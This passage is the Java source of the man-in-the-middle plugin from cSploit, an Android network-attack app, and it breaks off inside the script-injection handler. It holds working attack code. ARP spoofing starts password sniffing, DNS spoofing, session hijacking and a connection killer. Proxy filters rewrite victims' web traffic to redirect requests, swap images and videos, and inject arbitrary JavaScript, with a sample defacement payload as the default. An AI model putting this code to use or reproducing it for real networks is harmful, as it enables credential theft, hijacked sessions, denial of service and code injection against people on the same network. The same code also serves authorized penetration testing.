/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.plugins.mitm;

import android.annotation.TargetApi;
import android.content.ActivityNotFoundException;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.res.ColorStateList;
import android.database.Cursor;
import android.graphics.Color;
import android.net.Uri;
import android.os.AsyncTask;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.MediaStore.MediaColumns;
import android.view.LayoutInflater;
import android.view.View;
import android.view.View.OnClickListener;
import android.view.ViewGroup;
import android.widget.ArrayAdapter;
import android.widget.ImageView;
import android.widget.ListView;
import android.widget.ProgressBar;
import android.widget.TextView;
import android.widget.Toast;

import org.csploit.android.R;
import org.csploit.android.SettingsActivity;
import org.csploit.android.SettingsFragment;
import org.csploit.android.core.Child;
import org.csploit.android.core.ChildManager;
import org.csploit.android.core.Logger;
import org.csploit.android.core.Plugin;
import org.csploit.android.core.System;
import org.csploit.android.gui.BottomNav;
import org.csploit.android.gui.LiveLog;
import org.csploit.android.gui.dialogs.ChoiceDialog;
import org.csploit.android.gui.dialogs.ChoiceDialog.ChoiceDialogListener;
import org.csploit.android.gui.dialogs.ConfirmDialog;
import org.csploit.android.gui.dialogs.ConfirmDialog.ConfirmDialogListener;
import org.csploit.android.gui.dialogs.CustomFilterDialog;
import org.csploit.android.gui.dialogs.CustomFilterDialog.CustomFilterDialogListener;
import org.csploit.android.gui.dialogs.ErrorDialog;
import org.csploit.android.gui.dialogs.FinishDialog;
import org.csploit.android.gui.dialogs.InputDialog;
import org.csploit.android.gui.dialogs.InputDialog.InputDialogListener;
import org.csploit.android.gui.dialogs.RedirectionDialog;
import org.csploit.android.gui.dialogs.RedirectionDialog.RedirectionDialogListener;
import org.csploit.android.net.Network;
import org.csploit.android.net.Target;
import org.csploit.android.net.http.proxy.Proxy;
import org.csploit.android.net.http.proxy.Proxy.ProxyFilter;
import org.csploit.android.plugins.mitm.SpoofSession.OnSessionReadyListener;
import org.csploit.android.plugins.mitm.hijacker.Hijacker;
import org.csploit.android.tools.ArpSpoof;

import java.io.BufferedReader;
import java.io.FileReader;
import java.net.URL;
import java.util.ArrayList;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.regex.PatternSyntaxException;

//TODO: completely rewrite this class, it's monstrous
public class MITM extends Plugin
{
  private static final int SELECT_PICTURE = 1010;
  private static final int SELECT_SCRIPT = 1011;
  private static final Pattern YOUTUBE_PATTERN = Pattern.compile("youtube\\.com/.*\\?v=([a-z0-9_-]+)", Pattern.CASE_INSENSITIVE);

  private ListView mActionListView = null;
  private ActionAdapter mActionAdapter = null;
  private ArrayList<Action> mActions = new ArrayList<Action>();
  private Intent mImagePicker = null;
  private Intent mScriptPicker = null;
  private ProgressBar mCurrentActivity = null;
  private SpoofSession mSpoofSession = null;
  private Child mConnectionKillerProcess = null;
  private LiveLog mLog = null;
  private TextView mHeaderSubtitle = null;
  private TextView mTargetName = null;
  private TextView mTargetDetail = null;
  private TextView mStateChip = null;
  private TextView mStopSession = null;
  private String mRunningActionName = null;

  static class Action{
    public int resourceId;
    public String name;
    public String description;
    public OnClickListener listener;
    public ActionEnabler enabler;

    public Action(String name, String description, int resourceId, OnClickListener listener, ActionEnabler enabler){
      this.resourceId = resourceId;
      this.name = name;
      this.description = description;
      this.listener = listener;
      this.enabler = enabler;
    }

    public Action(String name, String description, OnClickListener listener){
      this(name, description, R.drawable.ic_hex_plugin, listener, null);
    }

    public interface ActionEnabler {
      boolean isEnabled();
    }
  }

  class ActionAdapter extends ArrayAdapter<Action>{
    private int mLayoutId = 0;
    private ArrayList<Action> mActions;

    public class ActionHolder{
      ImageView icon;
      TextView name;
      TextView description;
      ProgressBar activity;
    }

    public ActionAdapter(int layoutId, ArrayList<Action> actions){
      super(MITM.this, layoutId, actions);

      mLayoutId = layoutId;
      mActions = actions;
    }

    @TargetApi(Build.VERSION_CODES.JELLY_BEAN)
    @Override
    public View getView(int position, View convertView, ViewGroup parent){
      View row = convertView;
      ActionHolder holder = null;

      if(row == null){
        LayoutInflater inflater = (LayoutInflater) MITM.this.getSystemService(Context.LAYOUT_INFLATER_SERVICE);
        row = inflater.inflate(mLayoutId, parent, false);
        // Diseno 04: tarjeta negra con borde verde fosforescente,
        // icono en su caja y textos blanco/verde palido.
        row.setBackgroundResource(R.drawable.bg_design04_card);
        holder = new ActionHolder();
        holder.icon = (ImageView) row.findViewById(R.id.actionIcon);
        holder.name = (TextView) row.findViewById(R.id.itemName);
        holder.description = (TextView) row.findViewById(R.id.itemDescription);
        holder.activity = (ProgressBar) row.findViewById(R.id.itemActivity);
        row.setTag(holder);

      } else holder = (ActionHolder) row.getTag();

      final Action action = mActions.get(position);

      holder.icon.setImageResource(action.resourceId);
      holder.icon.setBackgroundResource(R.drawable.bg_design04_icon);
      holder.icon.setPadding(dp(8), dp(8), dp(8), dp(8));
      holder.name.setText(action.name);
      holder.name.setTextColor(Color.WHITE);
      holder.description.setText(action.description);
      holder.description.setTextColor(Color.rgb(0xB9, 0xD8, 0xC0));
      holder.activity.setIndeterminateTintList(
              ColorStateList.valueOf(Color.rgb(0x39, 0xFF, 0x6A)));
      // Las filas se reciclan al desplazar: el indicador sigue
      // a la accion en curso, no a la vista reutilizada.
      holder.activity.setVisibility(action.name.equals(mRunningActionName)
              ? View.VISIBLE : View.INVISIBLE);

      boolean enabled = action.enabler == null || action.enabler.isEnabled();
      row.setEnabled(enabled);
      row.setAlpha(enabled ? 1f : 0.45f);
      row.setOnClickListener(new OnClickListener(){
        @Override
        public void onClick(View v){
          if(mLog != null)
            mLog.log("Acción: " + action.name + ".");
          if(action.listener != null)
            action.listener.onClick(v);
          refreshSessionHeader();
          // Algunas acciones confirman en dialogo o fallan de
          // forma asincrona; el estado se relee poco despues.
          new Handler(Looper.getMainLooper()).postDelayed(new Runnable(){
            @Override
            public void run(){
              refreshSessionHeader();
            }
          }, 1200);
        }
      });

      return row;
    }
  }

  private int dp(int value){
    return Math.round(value * getResources().getDisplayMetrics().density);
  }

  private boolean isSessionRunning(){
    if(mSpoofSession != null || mConnectionKillerProcess != null)
      return true;
    if(mActionListView == null)
      return false;
    for(int i = 0; i < mActionListView.getChildCount(); i++){
      View row = mActionListView.getChildAt(i);
      if(row == null || !(row.getTag() instanceof ActionAdapter.ActionHolder))
        continue;
      ProgressBar activity = ((ActionAdapter.ActionHolder) row.getTag()).activity;
      if(activity != null && activity.getVisibility() == View.VISIBLE)
        return true;
    }
    return false;
  }

  private void syncRunningAction(){
    if(mActionListView == null)
      return;
    for(int i = 0; i < mActionListView.getChildCount(); i++){
      View row = mActionListView.getChildAt(i);
      if(row == null || !(row.getTag() instanceof ActionAdapter.ActionHolder))
        continue;
      ProgressBar activity = ((ActionAdapter.ActionHolder) row.getTag()).activity;
      int position = mActionListView.getPositionForView(row);
      if(activity != null && activity.getVisibility() == View.VISIBLE
              && position >= 0 && position < mActions.size()){
        mRunningActionName = mActions.get(position).name;
        return;
      }
    }
    if(!isSessionRunning())
      mRunningActionName = null;
  }

  /** Cabecera de la sesion con objetivo, red y estado reales. */
  private void refreshSessionHeader(){
    syncRunningAction();
    if(mTargetName == null)
      return;
    Target target = System.getCurrentTarget();
    Network network = System.getNetwork();
    String networkLabel = "";
    if(network != null){
      String ssid = network.getSSID();
      networkLabel = ssid != null && !ssid.isEmpty()
              ? ssid : network.getNetworkRepresentation();
    }
    if(mHeaderSubtitle != null)
      mHeaderSubtitle.setText(networkLabel.isEmpty()
              ? "MitM" : networkLabel + " · MitM");
    mTargetName.setText(target == null ? "Sin objetivo" : target.toString());
    String detail;
    if(target == null)
      detail = "Elige un objetivo en Dispositivos";
    else if(target.getType() == Target.Type.NETWORK)
      detail = "Red completa · " + target.getDisplayAddress();
    else if(network != null && network.haveGateway()
            && network.getGatewayAddress() != null)
      detail = target.getDisplayAddress() + " · Puerta "
              + network.getGatewayAddress().getHostAddress();
    else if(network != null && network.isTetheringEnabled())
      detail = target.getDisplayAddress() + " · Tethering activo";
    else
      detail = target.getDisplayAddress() + " · Sin puerta de enlace";
    mTargetDetail.setText(detail);

    boolean running = isSessionRunning();
    mStateChip.setText(running ? "● En vivo" : "○ Sin sesión");
    mStateChip.setTextColor(running
            ? Color.rgb(0x39, 0xFF, 0x6A) : Color.rgb(0xB9, 0xD8, 0xC0));
    if(mStopSession != null){
      mStopSession.setAlpha(running ? 1f : 0.35f);
      mStopSession.setTextColor(running
              ? Color.rgb(0x39, 0xFF, 0x6A) : Color.rgb(0xB9, 0xD8, 0xC0));
    }
    TextView actions = (TextView) findViewById(R.id.mitmStatActions);
    if(actions != null)
      actions.setText(String.valueOf(mActions.size()));
    TextView proxy = (TextView) findViewById(R.id.mitmStatProxyPort);
    if(proxy != null)
      proxy.setText(String.valueOf(System.HTTP_PROXY_PORT));
    TextView server = (TextView) findViewById(R.id.mitmStatServerPort);
    if(server != null)
      server.setText(String.valueOf(System.HTTP_SERVER_PORT));
    TextView https = (TextView) findViewById(R.id.mitmStatHttpsPort);
    if(https != null)
      https.setText(String.valueOf(System.HTTPS_REDIR_PORT));
  }

  public MITM(){
    super
      (
        R.string.mitm,
        R.string.mitm_desc,

        new Target.Type[]{Target.Type.ENDPOINT, Target.Type.NETWORK},
        R.layout.plugin_mitm,
        R.drawable.ic_hex_mitm
      );
  }

  @Override
  protected void onActivityResult(int request, int result, Intent intent){
    super.onActivityResult(request, result, intent);

    if(request == SELECT_PICTURE && result == RESULT_OK){
      try{
        Uri uri = intent.getData();
        String fileName = null,
          mimeType = null;

        if(uri != null){
          String[] columns = {MediaColumns.DATA};
          Cursor cursor = getContentResolver().query(uri, columns, null, null, null);
          cursor.moveToFirst();

          int index = cursor.getColumnIndex(MediaColumns.DATA);
          if(index != -1){
            fileName = cursor.getString(index);
          }

          cursor.close();
        }

        if(fileName == null){
          setStoppedState();
          new ErrorDialog( getString(R.string.error), getString(R.string.error_filepath2), MITM.this).show();
        } else{
          mimeType = System.getImageMimeType(fileName);
          mSpoofSession = new SpoofSession(true, true, fileName, mimeType);

          if(mCurrentActivity != null)
            if(mCurrentActivity != null)
            mCurrentActivity.setVisibility(View.VISIBLE);

          mSpoofSession.start(new OnSessionReadyListener(){
            @Override
            public void onSessionReady(){
              MITM.this.runOnUiThread(new Runnable(){
                @Override
                public void run(){
                  System.getProxy().setFilter(new Proxy.ProxyFilter(){
                    @Override
                    public String onDataReceived(String headers, String data){
                      String resource = System.getServer().getResourceURL();

                      // handle img tags
                      data = data.replaceAll
                        (
                          "(?i)<img([^/]+)src=(['\"])[^'\"]+(['\"])",
                          "<img$1src=$2" + resource + "$3"
                        );

                      // handle css background declarations
                      data = data.replaceAll
                        (
                          "(?i)background\\s*(:|-)\\s*url\\s*[\\(|:][^\\);]+\\)?.*",
                          "background: url(" + resource + ")"
                        );

                      return data;
                    }
                  });

                  Toast.makeText(MITM.this, getString(R.string.tap_again), Toast.LENGTH_LONG).show();
                }
              });
            }

            @Override
            public void onError(String error, int resId){
              error = error == null ? getString(resId) : error;
              setSpoofErrorState(error);
            }
          });
        }
      }
      catch(Exception e){
        System.errorLogging(e);
      }
    } else if(request == SELECT_SCRIPT && result == RESULT_OK){
      String fileName = null;

      if(intent != null && intent.getData() != null)
        fileName = intent.getData().getPath();

      if(fileName == null){
        new ErrorDialog( getString(R.string.error), getString(R.string.error_filepath), MITM.this).show();
      } else{
        try{

          StringBuffer buffer = new StringBuffer();
          BufferedReader reader = new BufferedReader(new FileReader(fileName));
          char[] buf = new char[1024];
          int read = 0;
          String js = "";

          while((read = reader.read(buf)) != -1){
            buffer.append(String.valueOf(buf, 0, read));
          }
          reader.close();

          js = buffer.toString().trim();

          if(js.startsWith("<script") == false && js.startsWith("<SCRIPT") == false)
            js = "<script type=\"text/javascript\">\n" + js + "\n</script>\n";

          mCurrentActivity.setVisibility(View.VISIBLE);

          Toast.makeText(MITM.this, getString(R.string.tap_again), Toast.LENGTH_LONG).show();

          final String code = js;
          mSpoofSession = new SpoofSession();
          mSpoofSession.start(new OnSessionReadyListener(){
            @Override
            public void onSessionReady(){
              System.getProxy().setFilter(new Proxy.ProxyFilter(){
                @Override
                public String onDataReceived(String headers, String data){
                  return data.replaceAll("(?i)</head>", code + "</head>");
                }
              });
            }

            @Override
            public void onError(String error, int resId){
              error = error == null ? getString(resId) : error;
              setSpoofErrorState(error);
            }
          });
        } catch(Exception e){
          new ErrorDialog(getString(R.string.error), getString(R.string.unexpected_file_error) + e.getMessage(), MITM.this).show();
        }
      }
    } else if(request == SettingsFragment.SETTINGS_DONE){
      new CheckForOpenPortsTask().execute();
    }
  }

  public class CheckForOpenPortsTask extends AsyncTask<Void, Void, Boolean>{
    private String mMessage = null;

    @Override
    protected Boolean doInBackground(Void... dummy){
            /*
             * Check if needed ports are available, otherwise inform the user.
	         */
      if(System.isPortAvailable(System.HTTP_PROXY_PORT) == false)
        mMessage = getString(R.string.the_port) + System.HTTP_PROXY_PORT + getString(R.string.error_proxy_port);

      else if(System.isPortAvailable(System.HTTP_SERVER_PORT) == false)
        mMessage = getString(R.string.the_port) + System.HTTP_SERVER_PORT + getString(R.string.error_mitm_port);

      else if(System.getSettings().getBoolean("PREF_HTTPS_REDIRECT", true) && System.isPortAvailable(System.HTTPS_REDIR_PORT) == false)
        mMessage = getString(R.string.the_port) + System.HTTPS_REDIR_PORT + getString(R.string.error_https_port);

      else
        mMessage = null;

      return true;
    }

    @Override
    protected void onPostExecute(Boolean result){
      if(mMessage != null){
        new ConfirmDialog( getString(R.string.warning), mMessage, MITM.this, new ConfirmDialogListener(){
          @Override
          public void onConfirm(){
            startActivityForResult(new Intent(MITM.this, SettingsActivity.class), SettingsFragment.SETTINGS_DONE);
          }

          @Override
          public void onCancel(){
            new FinishDialog(getString(R.string.error), getString(R.string.error_mitm_ports), MITM.this).show();
          }
        }).show();
      }
    }
  }

  private void setSpoofErrorState(final String error){
    MITM.this.runOnUiThread(new Runnable(){
      @Override
      public void run(){
        new ErrorDialog(getString(R.string.error), error, MITM.this).show();
        if(mLog != null)
          mLog.log("Error de sesión: " + error);

        mCurrentActivity = null;
        setStoppedState();
      }
    });
  }

  private void setStoppedState(){
    boolean somethingIsRunning = isSessionRunning();

    if(somethingIsRunning){
      Logger.debug("Stopping current jobs ...");

      if(mSpoofSession != null){
        mSpoofSession.stop();
        mSpoofSession = null;
      }
      // El boton de parada de la cabecera tambien debe matar el
      // cortador de conexiones y devolver el reenvio en
      // tethering, igual que tocar su accion otra vez.
      if(mConnectionKillerProcess != null){
        mConnectionKillerProcess.kill(2);
        mConnectionKillerProcess = null;
      }
      Network network = System.getNetwork();
      if(network != null && !network.haveGateway()
              && network.isTetheringEnabled())
        System.setForwarding(true);

      if(mActionListView != null){
        for(int i = 0; i < mActionListView.getChildCount(); i++){
          View row = mActionListView.getChildAt(i);
          if(row == null
                  || !(row.getTag() instanceof ActionAdapter.ActionHolder))
            continue;
          ProgressBar activity =
                  ((ActionAdapter.ActionHolder) row.getTag()).activity;
          if(activity != null)
            activity.setVisibility(View.INVISIBLE);
        }
      }
      mRunningActionName = null;
      if(mLog != null)
        mLog.log("Sesión detenida.");
    }
    refreshSessionHeader();
  }

  @Override
  public void onCreate(Bundle savedInstanceState){
	  SharedPreferences themePrefs = getSharedPreferences("THEME", 0);
		Boolean isDark = themePrefs.getBoolean("isDark", true);
		if (isDark) {
			setTheme(R.style.DarkTheme);
		} else {
			setTheme(R.style.AppTheme);
		}
		super.onCreate(savedInstanceState);

    new CheckForOpenPortsTask().execute();

    mActionListView = (ListView) findViewById(R.id.actionListView);
    mActionAdapter = new ActionAdapter(R.layout.plugin_mitm_list_item, mActions);

    mActionListView.setAdapter(mActionAdapter);

    mLog = new LiveLog(this);
    mHeaderSubtitle = (TextView) findViewById(R.id.mitmHeaderSubtitle);
    mTargetName = (TextView) findViewById(R.id.mitmTargetName);
    mTargetDetail = (TextView) findViewById(R.id.mitmTargetDetail);
    mStateChip = (TextView) findViewById(R.id.mitmStateChip);
    mStopSession = (TextView) findViewById(R.id.mitmStopSession);
    BottomNav.setup(this, findViewById(R.id.mitmRoot),
            BottomNav.TOOLS, null);
    findViewById(R.id.mitmBack).setOnClickListener(new OnClickListener(){
      @Override
      public void onClick(View v){
        onBackPressed();
      }
    });
    findViewById(R.id.mitmMenu).setOnClickListener(new OnClickListener(){
      @Override
      public void onClick(View v){
        // Ajustes reales de puertos/proxy de la sesion.
        startActivityForResult(new Intent(MITM.this, SettingsActivity.class),
                SettingsFragment.SETTINGS_DONE);
      }
    });
    mStopSession.setOnClickListener(new OnClickListener(){
      @Override
      public void onClick(View v){
        if(isSessionRunning())
          setStoppedState();
        else
          Toast.makeText(MITM.this, "Sin sesión activa",
                  Toast.LENGTH_SHORT).show();
      }
    });

    mImagePicker = new Intent(Intent.ACTION_PICK, android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI);
    mImagePicker.setType("image/*");
    mImagePicker.putExtra(Intent.EXTRA_LOCAL_ONLY, true);

    mScriptPicker = new Intent();
    mScriptPicker.addCategory(Intent.CATEGORY_OPENABLE);
    mScriptPicker.setType("text/*");
    mScriptPicker.setAction(Intent.ACTION_GET_CONTENT);
    mScriptPicker.putExtra(Intent.EXTRA_LOCAL_ONLY, true);

    mActions.add(new Action
            (
                    getString(R.string.mitm_simple_sniff),
                    getString(R.string.mitm_simple_sniff_desc),
                    R.drawable.ic_hex_mitm_sniffer,
                    new OnClickListener() {
                      @Override
                      public void onClick(View v) {
                        if (System.checkNetworking(MITM.this) == false)
                          return;

                        setStoppedState();

                        startActivity
                                (
                                        new Intent
                                                (
                                                        MITM.this,
                                                        Sniffer.class
                                                )
                                );
                        overridePendingTransition(R.anim.fadeout, R.anim.fadein);
                      }
                    }, null));

    mActions.add(new Action
    (
      getString(R.string.mitm_password_sniff),
      getString(R.string.mitm_password_sniff_desc),
      R.drawable.ic_hex_mitm_passwords,
      new OnClickListener(){
        @Override
        public void onClick(View v){
          if(!System.checkNetworking(MITM.this))
            return;

          setStoppedState();

          startActivity
            (
              new Intent
                (
                  MITM.this,
                  PasswordSniffer.class
                )
            );
          overridePendingTransition(R.anim.fadeout, R.anim.fadein);
        }
      }, null));


      mActions.add(new Action
              (
               getString(R.string.mitm_dns_spoofing),
               getString(R.string.mitm_dns_spoofing_desc),
               R.drawable.ic_hex_mitm_dns,
               new OnClickListener() {
               @Override
               public void onClick(View v) {
                    if (!System.checkNetworking(MITM.this))
                       return;

               setStoppedState();

               startActivity
               (
                  new Intent
                  (
                     MITM.this,
                     DNSSpoofing.class
                  )
               );
                 overridePendingTransition(R.anim.fadeout, R.anim.fadein);
                          }
      }, null));

    mActions.add(new Action
    (
      getString(R.string.mitm_session_hijack),
      getString(R.string.mitm_session_hijack_desc),
      R.drawable.ic_hex_mitm_hijack,
      new OnClickListener(){
        @Override
        public void onClick(View v){
          if (!System.checkNetworking(MITM.this))
            return;

          setStoppedState();

          startActivity
            (
              new Intent
                (
                  MITM.this,
                  Hijacker.class
                )
            );
          overridePendingTransition(R.anim.fadeout, R.anim.fadein);
        }
      }, null));

    mActions.add(new Action
    (
      getString(R.string.mitm_connection_kill),
      getString(R.string.mitm_connection_kill_desc),
      R.drawable.ic_hex_mitm_kill,
      new OnClickListener(){
        @Override
        public void onClick(View v){
          if (!System.checkNetworking(MITM.this))
            return;

          final ProgressBar activity = (ProgressBar) v.findViewById(R.id.itemActivity);

          if(activity.getVisibility() == View.INVISIBLE){
            if (System.getCurrentTarget().getType() != Target.Type.ENDPOINT) {
              new ErrorDialog(getString(R.string.error), getString(R.string.mitm_connection_kill_error), MITM.this).show();
            } else if(!System.getNetwork().haveGateway() && !System.getNetwork().isTetheringEnabled()) {
              new ErrorDialog(getString(R.string.error), "Connection killer requires a gateway or active Tethering", MITM.this).show();
            } else {
              setStoppedState();

              try {
                if(System.getNetwork().haveGateway()) {
                mConnectionKillerProcess = System.getTools().arpSpoof.spoof(System.getCurrentTarget(), new ArpSpoof.ArpSpoofReceiver() {

                  @Override
                  public void onStart(String cmd) {
                    super.onStart(cmd);
                    System.setForwarding(false);
                  }

                  @Override
                  public void onError(String line) {
                    MITM.this.runOnUiThread(new Runnable() {
                      @Override
                      public void run() {
                        Toast.makeText(MITM.this, "arpspoof error", Toast.LENGTH_LONG).show();
                        activity.setVisibility(View.INVISIBLE);
                        mConnectionKillerProcess = null;
                        mRunningActionName = null;
                        refreshSessionHeader();
                      }
                    });
                  }
                });
                } else {
                  mConnectionKillerProcess = null;
                  System.setForwarding(false);
                }

                activity.setVisibility(View.VISIBLE);

                Toast.makeText(MITM.this, getString(R.string.tap_again), Toast.LENGTH_LONG).show();
              } catch (ChildManager.ChildNotStartedException e) {
                Toast.makeText(MITM.this, getString(R.string.child_not_started), Toast.LENGTH_LONG).show();
              }
            }
          } else {

            if(mConnectionKillerProcess!=null) {
              mConnectionKillerProcess.kill(2);
              mConnectionKillerProcess = null;
            }

            if(!System.getNetwork().haveGateway() && System.getNetwork().isTetheringEnabled()) {
              System.setForwarding(true);
            }

            activity.setVisibility(View.INVISIBLE);
          }
        }
      }, new Action.ActionEnabler() {
      @Override
      public boolean isEnabled() {
        Network network = System.getNetwork();
        return network != null && (network.haveGateway()
                || network.isTetheringEnabled());
      }
    }));

    mActions.add(new Action
    (
      getString(R.string.mitm_redirect),
      getString(R.string.mitm_redirect_desc),
      R.drawable.ic_hex_mitm_redirect,
      new OnClickListener(){
        @Override
        public void onClick(View v){
          if(System.checkNetworking(MITM.this) == false)
            return;

          final ProgressBar activity = (ProgressBar) v.findViewById(R.id.itemActivity);

          if(activity.getVisibility() == View.INVISIBLE){
            setStoppedState();

            new RedirectionDialog( getString(R.string.mitm_redirection), MITM.this, new RedirectionDialogListener(){
              @Override
              public void onInputEntered(String address, String port){
                if(address.isEmpty() == false && port.isEmpty() == false){
                  try{
                    int iport = Integer.parseInt(port);

                    if(iport <= 0 || iport > 65535)
                      throw new Exception(getString(R.string.error_port_outofrange));

                    address = address.startsWith("http") ? address : "http://" + address;

                    URL url = new URL(address);
                    address = url.getHost();

                    activity.setVisibility(View.VISIBLE);
                    Toast.makeText(MITM.this, getString(R.string.tap_again), Toast.LENGTH_LONG).show();


                    final String faddress = address;
                    final int fport = iport;

                    mSpoofSession = new SpoofSession();

                    mSpoofSession.start(new OnSessionReadyListener(){
                      @Override
                      public void onSessionReady(){
                        System.getProxy().setRedirection(faddress, fport);
                      }

                      @Override
                      public void onError(String error, int resId){
                        error = error == null ? getString(resId) : error;
                        setSpoofErrorState(error);
                      }
                    });

                  } catch(Exception e){
                    new ErrorDialog(getString(R.string.error), e.getMessage(), MITM.this).show();
                  }
                } else
                  new ErrorDialog(getString(R.string.error), getString(R.string.error_invalid_address_or_port), MITM.this).show();
              }
            }).show();
          } else
            setStoppedState();
        }
      }, null));

    mActions.add(new Action
    (
      getString(R.string.mitm_image_replace),
      getString(R.string.mitm_image_replace_desc),
      R.drawable.ic_hex_mitm_image,
      new OnClickListener(){
        @Override
        public void onClick(View v){
          if(System.checkNetworking(MITM.this) == false)
            return;

          final ProgressBar activity = (ProgressBar) v.findViewById(R.id.itemActivity);

          if(activity.getVisibility() == View.INVISIBLE){
            setStoppedState();

            new ChoiceDialog(MITM.this, getString(R.string.choose_source), new String[]{ getString(R.string.local_images), "Web URL"}, new ChoiceDialogListener(){
              @Override
              public void onChoice(int choice){
                if(choice == 0){
                  try{
                    mCurrentActivity = activity;
                    startActivityForResult(mImagePicker, SELECT_PICTURE);
                  } catch(ActivityNotFoundException e){
                    new ErrorDialog(getString(R.string.error), getString(R.string.error_image_intent), MITM.this).show();
                  }
                } else{
                  new InputDialog
                    (
                      getString(R.string.image),
                      getString(R.string.enter_image_url),
                      "",
                      true,
                      false,
                      MITM.this,
                      new InputDialogListener(){
                        @Override
                        public void onInputEntered(String input){
                          String image = input.trim();

                          if(image.isEmpty() == false){
                            image = image.startsWith("http") ? image : "http://" + image;

                            activity.setVisibility(View.VISIBLE);

                            final String resource = image;
                            mSpoofSession = new SpoofSession();
                            try {
                              mSpoofSession.start(new OnSessionReadyListener(){
                                @Override
                                public void onSessionReady(){
                                  System.getProxy().setFilter(new ProxyFilter(){
                                    @Override
                                    public String onDataReceived(String headers, String data){
                                      // handle img tags
                                      data = data.replaceAll
                                        (
                                          "(?i)<img([^/]+)src=(['\"])[^'\"]+(['\"])",
                                          "<img$1src=$2" + resource + "$3"
                                        );

                                      // handle css background declarations
                                      data = data.replaceAll
                                        (
                                          "(?i)background\\s*(:|-)\\s*url\\s*[\\(|:][^\\);]+\\)?.*",
                                          "background: url(" + resource + ")"
                                        );

                                      return data;
                                    }
                                  });
                                }

                                @Override
                                public void onError(String error, int resId){
                                  error = error == null ? getString(resId) : error;
                                  setSpoofErrorState(error);
                                }
                              });

                              Toast.makeText(MITM.this, getString(R.string.tap_again), Toast.LENGTH_LONG).show();

                            } catch (ChildManager.ChildNotStartedException e) {
                              Toast.makeText(MITM.this, getString(R.string.child_not_started), Toast.LENGTH_LONG).show();
                            }
                          } else
                            new ErrorDialog(getString(R.string.error), getString(R.string.error_image_url), MITM.this).show();
                        }
                      }
                    ).show();
                }
              }
            }).show();


          } else{
            mCurrentActivity = null;
            setStoppedState();
          }
        }
      }, null));

    mActions.add(new Action
    (
      getString(R.string.mitm_video_replace),
      getString(R.string.mitm_video_replace_desc),
      R.drawable.ic_hex_mitm_video,
      new OnClickListener(){
        @Override
        public void onClick(View v){
          if(System.checkNetworking(MITM.this) == false)
            return;

          final ProgressBar activity = (ProgressBar) v.findViewById(R.id.itemActivity);

          if(activity.getVisibility() == View.INVISIBLE){
            setStoppedState();

            new InputDialog
              (
                getString(R.string.video),
                getString(R.string.enter_video_url),
                "https://www.youtube.com/watch?v=dQw4w9WgXcQ",
                true,
                false,
                MITM.this,
                new InputDialogListener(){
                  @Override
                  public void onInputEntered(String input){
                    final String video = input.trim();
                    Matcher matcher = YOUTUBE_PATTERN.matcher(input);

                    if(video.isEmpty() == false && matcher != null && matcher.find()){
                      final String videoId = matcher.group(1);

                      mSpoofSession = new SpoofSession();
                      try {
                        mSpoofSession.start(new OnSessionReadyListener(){
                          @Override
                          public void onSessionReady(){
                            System.getProxy().setFilter(new ProxyFilter(){
                              @Override
                              public String onDataReceived(String headers, String data){
                                if(data.matches("(?s).+/v=[a-zA-Z0-9_-]+.+"))
                                  data = data.replaceAll("(?s)/v=[a-zA-Z0-9_-]+", "/v=" + videoId);

                                else if(data.matches("(?s).+/v/[a-zA-Z0-9_-]+.+"))
                                  data = data.replaceAll("(?s)/v/[a-zA-Z0-9_-]+", "/v/" + videoId);

                                else if(data.matches("(?s).+/embed/[a-zA-Z0-9_-]+.+"))
                                  data = data.replaceAll("(?s)/embed/[a-zA-Z0-9_-]+", "/embed/" + videoId);

                                return data;
                              }
                            });
                          }

                          @Override
                          public void onError(String error, int resId){
                            error = error == null ? getString(resId) : error;
                            setSpoofErrorState(error);
                          }
                        });

                        activity.setVisibility(View.VISIBLE);

                        Toast.makeText(MITM.this, getString(R.string.tap_again), Toast.LENGTH_LONG).show();

                      } catch (ChildManager.ChildNotStartedException e) {
                        System.errorLogging(e);
                        Toast.makeText(MITM.this, getString(R.string.child_not_started), Toast.LENGTH_LONG).show();
                      }
                    } else
                      new ErrorDialog(getString(R.string.error), getString(R.string.error_video_url), MITM.this).show();
                  }
                }
              ).show();
          } else
            setStoppedState();
        }
      }, null));

    mActions.add(new Action
    (
      getString(R.string.mitm_script_injection),
      getString(R.string.mitm_script_injection_desc),
      R.drawable.ic_hex_mitm_injection,
      new OnClickListener(){
        @Override
        public void onClick(View v){
          if(!System.checkNetworking(MITM.this))
            return;

          final ProgressBar activity = (ProgressBar) v.findViewById(R.id.itemActivity);

          if(activity.getVisibility() == View.INVISIBLE){
            setStoppedState();

            new ChoiceDialog(MITM.this, getString(R.string.choose_method), new String[]{ getString(R.string.local_files), getString(R.string.custom_code)}, new ChoiceDialogListener(){
              @Override
              public void onChoice(int choice){
                if(choice == 0){
                  try{
                    mCurrentActivity = activity;
                    startActivityForResult(mScriptPicker, SELECT_SCRIPT);
                  } catch(ActivityNotFoundException e){
                    new ErrorDialog(getString(R.string.error), getString(R.string.error_file_intent), MITM.this).show();
                  }
                } else{
                  new InputDialog
                    (
                      "Javascript",
                      getString(R.string.enter_js_code),
                      "<script type=\"text/javascript\">\n" +
                        "  alert('This site has been hacked with cSploit!');\n" +
                        "</script>",
                      true,
                      false,
                      MITM.this,
                      new InputDialogListener(){
                        @Override
                        public void onInputEntered(String input){
                          final String js = input.trim();
                          if(js.isEmpty() == false || js.startsWith("<script") == false){

                            mSpoofSession = new SpoofSession();
                            try {
                              mSpoofSession.start(new OnSessionReadyListener(){
                                @Override
                                public void onSessionReady(){
                                  System.getProxy().setFilter(new ProxyFilter(){
                                    @Override
                                    public String onDataReceived(String headers, String data){
                                      return data.replaceAll("(?i)</head>", js + "</head>");
                                    }
                                  });
                                }

                                @Override
                                public void onError(String error, int resId){
                                  error = error == null ? getString(resId) : error;
                                  setSpoofErrorState(error);
                                }
                              });

